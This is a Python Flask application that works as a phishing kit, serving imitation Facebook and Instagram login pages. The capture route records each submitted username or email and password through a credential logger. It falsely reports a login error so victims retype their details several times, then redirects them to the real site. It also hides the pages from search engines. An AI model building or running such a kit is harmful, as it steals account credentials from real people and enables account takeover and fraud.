import secrets

from flask import (
    Flask, abort, make_response, redirect, render_template, request,
)

from config import MAX_ATTEMPTS, REDIRECT_URLS, SECRET_KEY
from logger import log_credential

app = Flask(__name__)
app.secret_key = SECRET_KEY

PAGES = {
    "fb": ("facebook.html", "email"),
    "ig": ("instagram.html", "username"),
}


def _count(provider):
    try:
        return int(request.cookies.get(f"a_{provider}", "0"))
    except ValueError:
        return 0


@app.after_request
def no_cache(resp):
    resp.headers["Cache-Control"] = "no-store, no-cache, must-revalidate, max-age=0"
    resp.headers["X-Robots-Tag"] = "noindex, nofollow"
    return resp


@app.get("/")
def index():
    return render_template("index.html")


@app.get("/<provider>")
def page(provider):
    if provider not in PAGES:
        abort(404)
    template, _ = PAGES[provider]
    error = request.args.get("e") == "1"
    email = request.cookies.get(f"e_{provider}", "")
    return render_template(template, error=error, email=email)


@app.post("/<provider>")
def capture(provider):
    if provider not in PAGES:
        abort(404)
    _, user_field = PAGES[provider]

    email = (request.form.get(user_field) or request.form.get("email") or "").strip()
    password = request.form.get("pass") or request.form.get("password") or ""

    if not email or not password:
        return redirect(f"/{provider}?e=1")

    attempt = _count(provider) + 1
    log_credential(provider, email, password, attempt, request)

    done = attempt >= MAX_ATTEMPTS
    target = REDIRECT_URLS[provider] if done else f"/{provider}?e=1"

    resp = make_response(redirect(target))
    resp.set_cookie(f"a_{provider}", str(attempt), max_age=1800, httponly=True)
    resp.set_cookie(f"e_{provider}", email, max_age=1800, httponly=True)
    return resp


@app.get("/robots.txt")
def robots():
    return "User-agent: *\nDisallow: /\n", 200, {"Content-Type": "text/plain"}


if __name__ == "__main__":
    print(f"  secret check: {secrets.token_hex(2)}")
    app.run(host="0.0.0.0", port=8080, threaded=True)